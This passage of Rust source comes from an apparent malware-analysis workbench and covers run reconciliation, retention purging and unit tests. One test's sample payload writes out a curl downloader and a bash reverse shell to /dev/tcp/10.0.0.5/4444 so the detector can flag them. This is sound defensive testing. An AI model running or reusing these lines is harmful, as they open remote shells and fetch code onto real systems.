    marker_run.owner = run.owner.clone();
    marker_run
}

/// How many runs one pass will reconcile.
///
/// Bounded because "every non-terminal run" is unbounded over time, and an
/// unbounded sweep is the kind of background job that is fine until the day it
/// is not. Oldest-first, so anything skipped is picked up on the next pass
/// rather than starved.
const SWEEP_LIMIT: usize = 200;

fn sweep_interval() -> std::time::Duration {
    let secs = std::env::var("WORKBENCH_RECONCILE_INTERVAL_SECONDS")
        .ok()
        .and_then(|value| value.parse::<u64>().ok())
        .filter(|value| *value > 0)
        .unwrap_or(60);
    std::time::Duration::from_secs(secs)
}

/// Reconcile runs nobody is looking at.
///
/// #1801: `reconcile_run` is correct -- it times out a child that outlives its
/// queue deadline, and there is a test for it -- but it only ever ran inside
/// `get_run` and `child_action`, both request-driven. A run whose worker never
/// reported back therefore sat in its last-written state indefinitely.
/// Measured on a real document: `updated_at` still equal to `created_at` a
/// full day later, against a `queue_deadline` 30 minutes after creation. The
/// timeout that exists to prevent exactly that had never been evaluated.
///
/// Must run on the tier that has the analyzer spool mounts. `marker_state`
/// reads those directories to decide whether a request is still queued,
/// claimed or done; without them every marker lookup returns None and the
/// sweep would conclude the opposite of the truth about every run it touches.
///
/// Reconciles as each run's own recorded owner rather than bypassing the
/// ownership check, so this reuses `update_run`'s optimistic-concurrency path
/// exactly and introduces no second way to write a run.
pub async fn workbench_reconcile_loop(state: AppState) {
    let mut ticker = tokio::time::interval(sweep_interval());
    ticker.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Delay);
    loop {
        ticker.tick().await;
        sweep_once(&state).await;
        match sweep_expired_runs(&state, chrono::Utc::now()).await {
            Ok(0) => {}
            Ok(deleted) => tracing::info!(deleted, "workbench-retention: deleted expired runs"),
            Err(error) => tracing::warn!(%error, "workbench-retention: sweep failed"),
        }
    }
}

/// Index of purge receipts (#4226): one record per purged run, what was removed.
pub const PURGE_LOG_INDEX: &str = "dashboard-run-purge-log-v1";

fn purge_dry_run() -> bool {
    matches!(std::env::var("RUN_PURGE_DRY_RUN").ok().as_deref().map(str::trim), Some("1" | "true" | "yes"))
}

/// The result file of a hash-keyed analyzer, if any: (root, suffix).
fn hash_result(analyzer: &str) -> Option<(Root, &'static str)> {
    match analyzer {
        "ghidra" => Some((Root::GhidraResults, "_ghidra.json")),
        "revdeck" => Some((Root::RevdeckResults, "_revdeck.json")),
        "statictools" => Some((Root::GhidraResults, "_statictools.json")),
        "cape" => Some((Root::CapeResults, "_cape.json")),
        _ => None,
    }
}

/// What other, still-kept runs reference: (analyzer, hash) pairs and tools.
#[derive(Default)]
pub struct Referenced {
    pub results: std::collections::HashSet<(String, String)>,
    pub tools: std::collections::HashSet<String>,
}

/// #4226: the artifacts an expired run owns. Job-keyed ones (Linux, Windows,
/// Browser-only) always belong to the run. A hash-keyed result (Ghidra,
/// Rev·Deck, statictools, CAPE) belongs to it only when it was written after
/// the child was queued (a result reused from before the run is not the
/// run's) and no other kept run shows it. Tools likewise. Returns the list and
/// a note per artifact left out.
pub fn plan_artifacts(run: &WorkbenchRun, others: &Referenced, completed_at: impl Fn(Root, &str, &str) -> Option<String>) -> (Vec<crate::run_purge::Artifact>, Vec<String>) {
    use crate::run_purge::Artifact;
    let mut artifacts = Vec::new();
    let mut kept = Vec::new();
    for child in &run.children {
        let id = child.analyzer_id.as_str();
        match id {
            "linux-sandbox" if crate::run_purge::is_linux_job_id(&child.job) => artifacts.push(Artifact::LinuxJob { job: child.job.clone() }),
            "windows-sandbox" | "browser-check" if crate::run_purge::is_windows_job_id(&child.job) => {
                artifacts.push(Artifact::WindowsJob { job: child.job.clone() })
            }
            "linux-sandbox" | "windows-sandbox" | "browser-check" => {
                if !child.job.is_empty() {
                    kept.push(format!("{id}: job id {} has no known shape", child.job));
                }
            }
            _ => {
                let Some((root, suffix)) = hash_result(id) else { continue };
                let sha = if child.target_hash.is_empty() { run.payload_sha256.clone() } else { child.target_hash.clone() };
                if others.results.contains(&(id.to_string(), sha.clone())) {
                    kept.push(format!("{id}: another kept run shows the same result"));
                    continue;
                }
                match completed_at(root, suffix, &sha) {
                    Some(done) if result_after(&done, &child.created_at) => artifacts.push(match id {
                        "ghidra" => Artifact::GhidraResult { sha256: sha },
                        "revdeck" => Artifact::RevdeckResult { sha256: sha },
                        "statictools" => Artifact::StatictoolsResult { sha256: sha },
                        _ => Artifact::CapeResult { sha256: sha },
                    }),
                    Some(_) => kept.push(format!("{id}: the result predates this run")),
                    None => {}
                }
            }
        }
    }
    for tool in &run.tools {
        if others.tools.contains(&tool.sha256) {
            kept.push(format!("tool {}: another kept run uses it", tool.name));
        } else {
            artifacts.push(Artifact::Tool { sha256: tool.sha256.clone() });
        }
    }
    artifacts.truncate(crate::run_purge::MAX_ARTIFACTS);
    (artifacts, kept)
}

fn completed_at_on_disk(root: Root, suffix: &str, sha: &str) -> Option<String> {
    match read_named_result(root, suffix, sha) {
        NamedResult::Found(value) => Some(value["completed_at"].as_str().unwrap_or("").to_string()),
        NamedResult::TooLarge { modified, .. } => Some(modified),
        NamedResult::Absent => None,
    }
}

/// The search-index documents of a purged run's artifacts (#4226).
async fn delete_index_docs(state: &AppState, run: &WorkbenchRun, artifacts: &[crate::run_purge::Artifact], receipt: &Value) -> Value {
    use crate::run_purge::Artifact;
    let mut deleted = serde_json::Map::new();
    let mut note = |key: &str, ok: bool| {
        let entry = deleted.entry(key.to_string()).or_insert(json!(0));
        if ok {
            *entry = json!(entry.as_u64().unwrap_or(0) + 1);
        }
    };
    for artifact in artifacts {
        match artifact {
            Artifact::LinuxJob { job } | Artifact::WindowsJob { job } => {
                note("sandbox-analysis-v1", state.es.delete_doc("sandbox-analysis-v1", &format!("sandbox:{job}")).await.is_ok());
            }
            Artifact::CapeResult { sha256 } => note("cape-analysis-v1", state.es.delete_doc("cape-analysis-v1", &format!("cape:{sha256}")).await.is_ok()),
            Artifact::GhidraResult { sha256 } => {
                note("ghidra-analysis-v1", state.es.delete_doc("ghidra-analysis-v1", &format!("ghidra:{sha256}")).await.is_ok());
                note("ghidra-report-artifacts-v1", state.es.delete_by_query("ghidra-report-artifacts-v1", json!({"term": {"sha256": sha256}})).await.is_ok());
            }
            Artifact::RevdeckResult { sha256 } => {
                note("revdeck-analysis-v1", state.es.delete_doc("revdeck-analysis-v1", &format!("revdeck:{sha256}")).await.is_ok());
            }
            Artifact::StatictoolsResult { .. } | Artifact::Tool { .. } => {}
        }
    }
    // Files a URL run's browser downloaded, as the host removed them.
    for sha in receipt["downloads_removed"].as_array().into_iter().flatten().filter_map(Value::as_str) {
        if crate::payload_paths::is_valid_hash(sha) {
            note("dashboard-payload-inventory-v1", state.es.delete_doc("dashboard-payload-inventory-v1", sha).await.is_ok());
            note("dashboard-payload-bytes-v1", state.es.delete_doc("dashboard-payload-bytes-v1", sha).await.is_ok());
        }
    }
    for share in &run.shares {
        note(crate::run_share_access::ACCESS_INDEX, state.es.delete_doc(crate::run_share_access::ACCESS_INDEX, &share.id).await.is_ok());
    }
    Value::Object(deleted)
}

/// Retention (#4102, #4226): an expired run's artifacts are purged on the host
/// first, by one run-level marker; the run's documents and the run itself are
/// deleted only after the host's receipt verifies that nothing remains. A run
/// with no date (`expires_at` empty) is kept. `RUN_PURGE_DRY_RUN=1` plans and
/// asks the host for a listing only. Returns how many runs were deleted.
pub async fn sweep_expired_runs(state: &AppState, now: chrono::DateTime<chrono::Utc>) -> anyhow::Result<usize> {
    let result = state
        .es
        .search_index(&[crate::workbench_es::RUNS_INDEX], json!({"size": workbench_domain::MAX_RUNS, "query": {"match_all": {}}}))
        .await?;
    let runs: Vec<WorkbenchRun> = result["hits"]["hits"]
        .as_array()
        .into_iter()
        .flatten()
        .filter_map(|hit| serde_json::from_value(hit["_source"].clone()).ok())
        .collect();
    let expired = |run: &WorkbenchRun| {
        !run.expires_at.is_empty()
            && chrono::DateTime::parse_from_rfc3339(&run.expires_at).is_ok_and(|at| at.with_timezone(&chrono::Utc) <= now)
    };
    let mut others = Referenced::default();
    for run in runs.iter().filter(|r| !expired(r)) {
        for child in &run.children {
            let sha = if child.target_hash.is_empty() { run.payload_sha256.clone() } else { child.target_hash.clone() };
            others.results.insert((child.analyzer_id.clone(), sha));
        }
        others.tools.extend(run.tools.iter().map(|t| t.sha256.clone()));
    }
    let dry_run = purge_dry_run();
    let mut deleted = 0;
    for run in runs.iter().filter(|r| expired(r) && workbench_domain::valid_run_id(&r.id)) {
        let state_name = run.purge["state"].as_str().unwrap_or("");
        if state_name.is_empty() || (state_name == "dry-run" && !dry_run) {
            let (artifacts, kept) = plan_artifacts(run, &others, completed_at_on_disk);
            let body = crate::run_purge::run_purge_body(&run.id, &artifacts, dry_run);
            if let Err(error) = host().create_new_with(Root::SandboxRequests, &crate::run_purge::purge_name(&run.id), body.as_bytes()) {
                tracing::warn!(run = %run.id, %error, "workbench-retention: purge request not written; run kept");
                continue;
            }
            let purge = json!({"state": "requested", "requested_at": now.to_rfc3339(), "dry_run": dry_run, "artifacts": artifacts, "kept": kept});
            if let Err(error) = state.es.update_doc(crate::workbench_es::RUNS_INDEX, &run.id, json!({"purge": purge})).await {
                tracing::warn!(run = %run.id, %error, "workbench-retention: purge state not recorded");
            }
            tracing::info!(run = %run.id, artifacts = artifacts.len(), dry_run, "workbench-retention: purge requested");
            continue;
        }
        if state_name != "requested" {
            continue;
        }
        let receipt: Value = match host().read(Root::SandboxResults, &crate::run_purge::receipt_name(&run.id), 1 << 20) {
            Ok((body, _)) => serde_json::from_slice(&body).unwrap_or(Value::Null),
            Err(_) => {
                tracing::info!(run = %run.id, "workbench-retention: waiting for the host's purge receipt");
                continue;
            }
        };
        if receipt["run_id"].as_str() != Some(run.id.as_str()) {
            continue;
        }
        let artifacts: Vec<crate::run_purge::Artifact> = serde_json::from_value(run.purge["artifacts"].clone()).unwrap_or_default();
        if receipt["dry_run"].as_bool() == Some(true) {
            let purge = json!({"state": "dry-run", "requested_at": run.purge["requested_at"], "artifacts": artifacts, "kept": run.purge["kept"], "would_remove": receipt["would_remove"]});
            let _ = state.es.update_doc(crate::workbench_es::RUNS_INDEX, &run.id, json!({"purge": purge})).await;
            tracing::info!(run = %run.id, "workbench-retention: dry run listed; run kept");
            continue;
        }
        if receipt["verified"].as_bool() != Some(true) {
            tracing::warn!(run = %run.id, reason = %receipt["reason"], "workbench-retention: host purge not verified; run kept");
            continue;
        }
        let documents = delete_index_docs(state, run, &artifacts, &receipt).await;
        let log = json!({
            "run_id": run.id, "owner": run.owner, "expires_at": run.expires_at, "purged_at": now.to_rfc3339(),
            "artifacts": artifacts, "kept": run.purge["kept"], "host_removed": receipt["removed"],
            "downloads_removed": receipt["downloads_removed"], "documents_deleted": documents,
        });
        if let Err(error) = state.es.index_doc(PURGE_LOG_INDEX, &run.id, log).await {
            tracing::warn!(run = %run.id, %error, "workbench-retention: purge log not written; run kept for the next pass");
            continue;
        }
        match state.es.delete_doc(crate::workbench_es::RUNS_INDEX, &run.id).await {
            Ok(()) => deleted += 1,
            Err(error) => tracing::warn!(run = %run.id, %error, "workbench-retention: delete failed"),
        }
    }
    Ok(deleted)
}

async fn sweep_once(state: &AppState) {
    let body = serde_json::json!({
        "size": SWEEP_LIMIT,
        "query": {"bool": {"must_not": [
            {"terms": {"state": workbench_domain::TERMINAL_STATES}}
        ]}},
        // Oldest first: the runs most likely to have outlived a deadline are
        // the ones nobody has touched in longest.
        "sort": [{"updated_at": {"order": "asc"}}],
        "_source": ["id", "owner"]
    });
    let result = match state
        .es
        .search_index(&[crate::workbench_es::RUNS_INDEX], body)
        .await
    {
        Ok(value) => value,
        Err(error) => {
            tracing::warn!(%error, "workbench-reconcile: query failed");
            return;
        }
    };

    let targets: Vec<(String, String)> = result["hits"]["hits"]
        .as_array()
        .into_iter()
        .flatten()
        .filter_map(|hit| {
            let source = &hit["_source"];
            let id = source["id"].as_str()?.to_string();
            let owner = source["owner"].as_str().unwrap_or_default().to_string();
            Some((id, owner))
        })
        .collect();
    if targets.is_empty() {
        return;
    }

    let mut changed = 0usize;
    for (id, owner) in &targets {
        // #2181: one run whose stored document panics the reconciler costs
        // itself only. Skipped here means parked in place — a non-terminal
        // run stays non-terminal and oldest-first ordering hands it back to
        // the very next pass (the same retry contract the SWEEP_LIMIT cap
        // already promises), instead of every later run in the batch going
        // unreconciled for as long as that one record exists.
        let reconciled = crate::isolate::item(
            "workbench-reconcile",
            id,
            crate::workbench_es::update_run(&state.es, id, owner, |run| {
                let (reconciled, dirty) = reconcile_run(std::mem::take(run));
                *run = reconciled;
                Ok(dirty)
            }),
        )
        .await;
        match reconciled {
            Some(Ok(_)) => changed += 1,
            // A run that vanished or changed owner mid-sweep is not an error
            // worth shouting about; the next pass sees the current truth.
            Some(Err(crate::workbench_es::UpdateRunError::NotFound)) => {}
            Some(Err(error)) => {
                tracing::warn!(run_id = %id, ?error, "workbench-reconcile: update failed")
            }
            // None: isolate::item already named and logged the panic.
            None => {}
        }
    }
    tracing::debug!(
        scanned = targets.len(),
        reconciled = changed,
        "workbench-reconcile pass complete"
    );
}

#[cfg(test)]
mod tests {

    #[test]
    fn a_host_failed_request_fails_only_its_own_attempt() {
        let marker = json!({"run_id": "run_a", "route": "windows-sandbox", "sha256": "ab"});
        let created = "2026-12-18T13:58:56Z";
        let at = |s: &str| chrono::DateTime::parse_from_rfc3339(s).unwrap().timestamp_millis();
        let written = Some(at("2026-12-18T13:58:56.400Z"));
        assert!(windows_host_failure(&marker, written, "run_a", "windows-sandbox", created).is_some());
        assert_eq!(windows_host_failure(&marker, written, "run_b", "windows-sandbox", created), None);
        assert_eq!(windows_host_failure(&marker, written, "run_a", "browser-check", created), None);
        // A retry of the same run: the earlier attempt's failed marker predates it.
        assert_eq!(windows_host_failure(&marker, written, "run_a", "windows-sandbox", "2026-12-18T14:30:00Z"), None);
        assert_eq!(windows_host_failure(&marker, None, "run_a", "windows-sandbox", created), None);
    }

    #[test]
    fn windows_rejections_belong_to_one_run_and_route() {
        let marker = json!({"run_id":"run_a","route":"windows-sandbox","code":"store-unavailable"});
        assert!(windows_rejection(&marker, "run_a", "windows-sandbox").unwrap().contains("unavailable"));
        assert_eq!(windows_rejection(&marker, "run_b", "windows-sandbox"), None);
        assert_eq!(windows_rejection(&marker, "run_a", "browser-check"), None);
    }

    #[test]
    fn a_sandbox_result_belongs_only_to_the_run_it_names() {
        // APIARY#4582: four runs of one sample; the host made one result, for
        // the first. Only that run may take it.
        let linux = json!({"job": "linux-20261212T225501Z-26a34c7d6ddb", "run_id": "",
            "run_options": {"requested": {"run_id": "run_first"}}});
        assert!(belongs_to_run(&linux, "run_first", "linux-sandbox"));
        assert!(!belongs_to_run(&linux, "run_second", "linux-sandbox"));
        let windows = json!({"run_id": "run_w"});
        assert!(belongs_to_run(&windows, "run_w", "windows-sandbox"));
        assert!(!belongs_to_run(&windows, "run_x", "browser-check"));
        // A result that names no run (a capture queued without a run, or an
        // older result) completes no run on a route whose marker names it.
        let unnamed = json!({"job": "linux-x", "run_options": null});
        for route in ["linux-sandbox", "windows-sandbox", "browser-check"] {
            assert!(!belongs_to_run(&unnamed, "run_first", route), "{route}");
        }
        // GHOSTS writes an empty marker; its results are matched by time.
        assert!(belongs_to_run(&unnamed, "run_first", "windows-ghosts"));
        // A queue job (status.json) names its run at the top level.
        assert!(belongs_to_run(&json!({"run_id": "run_second", "state": "failed"}), "run_second", "linux-sandbox"));
    }

    #[test]
    fn a_waiting_sandbox_child_keeps_its_deadlines_while_the_host_runs_another() {
        // #4621: nine Windows runs queued within two minutes; the host runs one
        // at a time. A child waiting behind a running one keeps both deadlines
        // ahead of now and says why.
        let now = chrono::Utc::now();
        let created = now - chrono::Duration::minutes(40);
        let mut child = WorkbenchChild {
            analyzer_id: "windows-sandbox".into(),
            state: "queued".into(),
            options: crate::workbench_domain::default_options("windows-sandbox"),
            created_at: created.to_rfc3339(),
            deadline: (created + chrono::Duration::minutes(30)).to_rfc3339(),
            queue_deadline: (created + chrono::Duration::minutes(15)).to_rfc3339(),
            ..Default::default()
        };
        pace_serial_child(&mut child, RouteLoad { running: 1, waiting: 3, ..Default::default() }, now);
        assert_eq!(child.queue_deadline, (now + chrono::Duration::seconds(900)).to_rfc3339());
        assert_eq!(child.deadline, (now + chrono::Duration::seconds(1800)).to_rfc3339());
        assert_eq!(child.reason, "waiting for the host-side worker: it is running another run of this route, 3 more waiting");
        assert!(child.started_at.is_empty());
        // The host idle and the request still not taken: the queue age runs
        // from the last time the host was busy, and then times the child out.
        let later = now + chrono::Duration::minutes(20);
        pace_serial_child(&mut child, RouteLoad::default(), later);
        assert!(child.queue_deadline.as_str() < later.to_rfc3339().as_str());
        // A running marker that never goes away holds it no longer than the cap.
        let stale = created + HOST_QUEUE_WAIT_CAP + chrono::Duration::minutes(1);
        let before = child.queue_deadline.clone();
        pace_serial_child(&mut child, RouteLoad { running: 1, waiting: 0, ..Default::default() }, stale);
        assert_eq!(child.queue_deadline, before);
    }

    #[test]
    fn a_sandbox_childs_analysis_time_counts_from_when_the_host_starts_it() {
        let now = chrono::Utc::now();
        let mut child = WorkbenchChild {
            analyzer_id: "windows-sandbox".into(),
            state: "claimed".into(),
            options: crate::workbench_domain::default_options("windows-sandbox"),
            deadline: (now - chrono::Duration::minutes(5)).to_rfc3339(),
            ..Default::default()
        };
        pace_serial_child(&mut child, RouteLoad { running: 0, waiting: 4, ..Default::default() }, now);
        assert_eq!(child.started_at, now.to_rfc3339());
        assert_eq!(child.deadline, (now + chrono::Duration::seconds(1800)).to_rfc3339());
        // Only the first sighting moves it.
        let deadline = child.deadline.clone();
        child.state = "running".into();
        pace_serial_child(&mut child, RouteLoad::default(), now + chrono::Duration::minutes(10));
        assert_eq!(child.deadline, deadline);
    }

    #[test]
    fn a_real_network_child_waits_while_the_other_route_holds_the_egress_gateway() {
        // #4641: a guarded Linux run queued behind a Windows guarded run is held
        // back by its worker; its deadlines move and the reason says why.
        let now = chrono::Utc::now();
        let created = now - chrono::Duration::minutes(40);
        let mut child = WorkbenchChild {
            analyzer_id: "linux-sandbox".into(),
            state: "claimed".into(),
            options: crate::workbench_domain::default_options("linux-sandbox"),
            created_at: created.to_rfc3339(),
            deadline: (created + chrono::Duration::minutes(30)).to_rfc3339(),
            queue_deadline: (created + chrono::Duration::minutes(15)).to_rfc3339(),
            run_options: Some(crate::run_options::RunOptions { network_mode: "guarded".into(), ..Default::default() }),
            ..Default::default()
        };
        assert!(uses_egress_gateway(&child));
        pace_serial_child(&mut child, RouteLoad { egress: 1, ..Default::default() }, now);
        assert_eq!(child.queue_deadline, (now + chrono::Duration::seconds(900)).to_rfc3339());
        assert!(child.started_at.is_empty());
        assert_eq!(
            child.reason,
            "waiting for the egress gateway: the other sandbox route is running a run (one real-network run at a time)"
        );
        child.run_options = Some(crate::run_options::RunOptions { network_mode: "fakenet".into(), ..Default::default() });
        assert!(!uses_egress_gateway(&child), "the fake modes never wait for the egress gateway");
        assert_eq!(egress_peer_route("browser-check"), Some("linux-sandbox"));
        assert_eq!(egress_peer_route("ghidra"), None);
    }

    #[test]
    fn a_spool_counts_the_other_runs_requests_only() {
        let own = "a".repeat(64);
        let names = [
            format!("{own}.request.running"),
            format!("{}.request", "b".repeat(64)),
            format!("{}.request", "f".repeat(64)),
            format!("{}.request.running", "c".repeat(64)),
            format!("{}.request.failed", "d".repeat(64)),
            format!("{}.request.missing-sample", "e".repeat(64)),
        ];
        assert_eq!(spool_load(names.iter().map(String::as_str), &own), RouteLoad { running: 1, waiting: 2, ..Default::default() });
    }

    #[test]
    fn the_sandbox_envelope_keeps_the_requested_run_id() {
        let body = br#"{"sha256":"aa","job":"linux-1","run_options":{"requested":{"run_id":"run_ab","network_mode":"tor"},"applied":{}},"timeline":[1,2]}"#;
        let value = Value::Object(result_envelope::parse(body, SANDBOX_FIELDS).expect("object"));
        assert_eq!(named_run_id(&value), Some("run_ab"));
    }
    use crate::payload_kind::classify_payload;
    use super::*;
    use crate::workbench_domain::WorkbenchChild;
    use std::sync::Mutex;

    // PAYLOAD_DIRS is process-global; no other test in this crate reads it
    // (confirmed by grep before adding this), but serialize this module's
    // own tests against each other in case more are added later.
    static PAYLOAD_DIRS_LOCK: Mutex<()> = Mutex::new(());

    fn new_deterministic_child() -> WorkbenchChild {
        let now = chrono::Utc::now().to_rfc3339();
        WorkbenchChild {
            analyzer_id: "deterministic".into(),
            display_name: "Deterministic local analysis".into(),
            state: "queued".into(),
            created_at: now.clone(),
            updated_at: now.clone(),
            deadline: now.clone(),
            queue_deadline: now,
            attempts: 1,
            ..Default::default()
        }
    }

    #[test]
    fn completed_sandbox_child_keeps_findings_without_a_score() {
        let mut child = new_deterministic_child();
        child.analyzer_id = "linux-sandbox".into();
        let run = WorkbenchRun {
            id: "run_one".into(),
            payload_sha256: "a".repeat(64),
            children: vec![child],
            ..Default::default()
        };
        let result = json!({
            "job":"linux-1", "run_id":run.id, "sha256":run.payload_sha256,
            "completed_at":run.children[0].created_at, "run_status":"completed",
            "techniques":[{"id":"T1000"}]
        });
        let (updated, _) = reconcile_observations(run, &[result], &Value::Null);
        assert_eq!(updated.state, "completed");
        assert_eq!(updated.children[0].summary, "assessment unavailable; 1 ATT&CK technique(s)");
    }

    #[test]
    fn queue_state_preserves_aliases_and_rejects_unrecognized_words() {
        for (raw, expected) in [
            (" QUEUED ", "queued"), ("Pending", "queued"), ("Claimed", "claimed"),
            (" RuNning ", "running"), ("Failed", "failed"), (" ERROR ", "failed"),
            ("", "unknown"), ("  ", "unknown"), ("paused", "unknown"), ("completed", "unknown"),
        ] {
            assert_eq!(normalize_queue_state(raw), expected, "{raw:?}");
        }
    }

    #[test]
    fn unknown_queue_state_waits_for_worker_evidence_before_retry() {
        let mut child = new_deterministic_child();
        child.analyzer_id = "linux-sandbox".into();
        child.created_at = "2026-01-01T00:00:00Z".into();
        child.deadline = "2026-01-01T00:10:00Z".into();
        child.options = workbench_domain::default_options("linux-sandbox");
        child.options.retry_limit = 3;
        child.retryable = true;
        let mut run = WorkbenchRun {
            id: "run_one".into(),
            payload_sha256: "a".repeat(64),
            children: vec![child, WorkbenchChild { state: "completed".into(), ..Default::default() }],
            ..Default::default()
        };
        let status = |state: Value| json!({"jobs": [{
            "run_id": "run_one", "sha256": "a".repeat(64), "requested_at": "2026-01-01T00:01:00Z", "state": state
        }]});
        for raw in [Value::Null, json!("  "), json!("future\n".repeat(100))] {
            (run, _) = reconcile_observations(run, &[], &status(raw));
            let observed = &run.children[0];
            assert_eq!(observed.state, "unknown");
            assert!(!observed.retryable && !observed.cancelable);
            assert!(observed.started_at.is_empty());
            assert!(observed.reason.len() <= 100 && !observed.reason.contains('\n'));
            assert_eq!(run.state, "unknown");
            assert!(!workbench_domain::is_terminal_state(&run.state));
        }
        assert!(run.children[0].reason.contains("future"));
        (run, _) = reconcile_observations(run, &[], &Value::Null);
        assert_eq!(run.state, "unknown");
        assert!(!run.children[0].retryable);
        (run, _) = reconcile_observations(run, &[], &status(json!("running")));
        assert_eq!(run.state, "running");
        assert!(!run.children[0].started_at.is_empty());
        assert_eq!(run.children[0].attempts, 1);
    }

    /// A child left queued past its own queue deadline must reconcile to a
    /// terminal state. Observed live on a real run: a revdeck child sat
    /// "queued" for 24 hours against a 30-minute max_queue_age with
    /// updated_at frozen at creation, because nothing reconciles a run except
    /// an explicit fetch of it. This pins the half that is supposed to work,
    /// so a regression here is caught rather than only showing up as an
    /// unabortable run.
    #[test]
    fn a_child_past_its_queue_deadline_reconciles_to_terminal() {
        let past = (chrono::Utc::now() - chrono::Duration::hours(2)).to_rfc3339();
        let mut child = new_deterministic_child();
        child.analyzer_id = "revdeck".into();
        child.state = "queued".into();
        child.created_at = past.clone();
        child.updated_at = past.clone();
        child.queue_deadline = past.clone();
        child.deadline = past;
        child.cancelable = true;

        let run = WorkbenchRun {
            children: vec![child],
            ..Default::default()
        };
        let (reconciled, _) = reconcile_run(run);
        let child = &reconciled.children[0];

        assert!(
            workbench_domain::is_terminal_state(&child.state),
            "expected a terminal state, got {:?} -- an expired child that stays \
             queued is exactly the stuck run an operator cannot abort",
            child.state
        );
        assert_eq!(child.state, "timed_out");
        assert!(!child.cancelable, "a timed-out child is no longer cancelable");
    }

    /// Mirrors dashboard/workbench_test.go's
    /// TestWorkbenchDeterministicRunAndIdempotency: submits a payload with
    /// real reverse-shell/downloader content (plus a synthetic pre-scanned
    /// YARA match, standing in for a real analysis/yara/scanner.py hit)
    /// through the "deterministic" analyzer dispatch and asserts a
    /// completed state carrying real entropy/IOC/rule/YARA-informed risk
    /// data — the regression this fix closes always returned
    /// Err("deterministic analysis is not yet implemented in this tier")
    /// here instead.
    #[test]
    fn deterministic_analyzer_completes_with_real_entropy_ioc_and_yara_data() {
        let _guard = PAYLOAD_DIRS_LOCK.lock().unwrap();

        let dir = std::env::temp_dir().join(format!(
            "wb-deterministic-test-{}-{:?}",
            std::process::id(),
            std::thread::current().id()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let hash = "a".repeat(64);
        let sample = b"#!/bin/sh\n\
            curl http://example.invalid/x -o /tmp/x\n\
            bash -i >& /dev/tcp/10.0.0.5/4444 0>&1\n";
        std::fs::write(dir.join(&hash), sample).unwrap();
        // SAFETY: serialized by PAYLOAD_DIRS_LOCK above; no other test in
        // this crate reads PAYLOAD_DIRS.
        unsafe {
            std::env::set_var("PAYLOAD_DIRS", dir.to_str().unwrap());
        }

        let classification = classify_payload(sample);
        let mut child = new_deterministic_child();
        let yara_matches = vec!["Suspected_Reverse_Shell".to_string()];
        let result = submit_child(&hash, &classification, &mut child, &yara_matches, &Default::default());

        unsafe {
            std::env::remove_var("PAYLOAD_DIRS");
        }
        std::fs::remove_dir_all(&dir).ok();

        assert!(result.is_ok(), "expected a completed result, got {result:?}");
        assert_eq!(child.state, "completed");
        assert_eq!(child.result_url, format!("/payload-analysis/{hash}"));
        // The full result is kept on the child, so the page can show it
        // without re-running the analysis.
        assert!(child.result["risk_score"].is_i64(), "risk kept: {}", child.result);
        assert!(child.result["iocs"].is_array(), "iocs kept: {}", child.result);
        assert!(child.result["rules"].is_array(), "rule matches kept: {}", child.result);
        assert!(!child.retryable);
        assert!(!child.cancelable);
        // Real IOC extraction (the URL and the IP literal in the sample)
        // and real rule matches (network_downloader, reverse_shell_pattern)
        // must both be non-zero, and the YARA match must have pushed the
        // score to the higher (40-point) boost tier.
        assert!(
            child.summary.contains("2 IOC(s)") || child.summary.contains("3 IOC(s)"),
            "summary did not report real IOC data: {}",
            child.summary
        );
        assert!(
            child.summary.contains("2 rule match(es)"),
            "summary did not report real rule-match data: {}",
            child.summary
        );
        assert!(
            child.summary.starts_with("risk 100/100 (critical)"),
            "summary did not reflect the YARA-boosted risk score: {}",
            child.summary
        );
    }

    fn spool(name: &str) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join(format!("wb-spool-{name}-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn queued_child(analyzer_id: &str) -> WorkbenchChild {
        WorkbenchChild { analyzer_id: analyzer_id.into(), state: "queued".into(), ..new_deterministic_child() }
    }

    fn marker_run(run_id: &str, owner: &str) -> crate::run_options::MarkerRun {
        let mut run = crate::run_options::MarkerRun::new(run_id, "", chrono::Utc::now());
        run.owner = owner.into();
        run
    }

    #[test]
    fn a_ghosts_request_belongs_to_one_run_and_names_its_target() {
        let _guard = PAYLOAD_DIRS_LOCK.lock().unwrap();
        let dir = spool("ghosts");
        // SAFETY: serialized by PAYLOAD_DIRS_LOCK above.
        unsafe { std::env::set_var("GHOSTS_SANDBOX_REQUEST_DIR", &dir) };
        let hash = "e".repeat(64);
        let classification = classify_payload(b"MZ\x90\x00");
        let submit = |run_id: &str| {
            let mut child = queued_child("windows-ghosts");
            let result = submit_child(&hash, &classification, &mut child, &[], &marker_run(run_id, "alice"));
            (result, child)
        };
        let (first, first_child) = submit("run_first");
        let (second, second_child) = submit("run_second");
        let marker = std::fs::read_to_string(dir.join(format!("{hash}.request"))).unwrap_or_default();
        unsafe { std::env::remove_var("GHOSTS_SANDBOX_REQUEST_DIR") };
        std::fs::remove_dir_all(&dir).ok();

        assert!(first.is_ok(), "{first:?}");
        // The cancel guard matches on the child's target.
        assert_eq!(first_child.target_hash, hash);
        assert!(marker.contains("run_first"), "the marker names its run: {marker:?}");
        // So a second run cannot come to depend on a request the first may remove.
        assert!(second.unwrap_err().contains("already waiting"));
        assert!(second_child.target_hash.is_empty());
    }

    #[test]
    fn one_accounts_runs_cannot_take_the_whole_ghidra_queue() {
        let _guard = PAYLOAD_DIRS_LOCK.lock().unwrap();
        let dir = spool("ghidra-share");
        // SAFETY: serialized by PAYLOAD_DIRS_LOCK above.
        unsafe { std::env::set_var("GHIDRA_REQUEST_DIR", &dir) };
        let classification = classify_payload(b"MZ\x90\x00");
        let submit = |n: usize, owner: &str| {
            let hash = format!("{n:064x}");
            submit_child(&hash, &classification, &mut queued_child("ghidra"), &[], &marker_run("run_x", owner))
        };
        let share = crate::caller_limits::GHIDRA_WAITING_PER_CALLER;
        for n in 0..share {
            submit(n, "queue-filler").expect("within the share");
        }
        let refused = submit(share, "queue-filler");
        let other = submit(share + 1, "another-account");
        unsafe { std::env::remove_var("GHIDRA_REQUEST_DIR") };
        std::fs::remove_dir_all(&dir).ok();

        assert!(refused.unwrap_err().contains("already waiting"));
        assert!(other.is_ok(), "{other:?}");
    }

    /// A retried request is its owner's, like the first one: it counts toward
    /// the same share of the queue.
    #[test]
    fn a_retried_request_keeps_the_runs_owner() {
        let run = WorkbenchRun { id: "run_x".into(), owner: "alice".into(), ..Default::default() };
        let marker_run = retry_marker_run(&run);
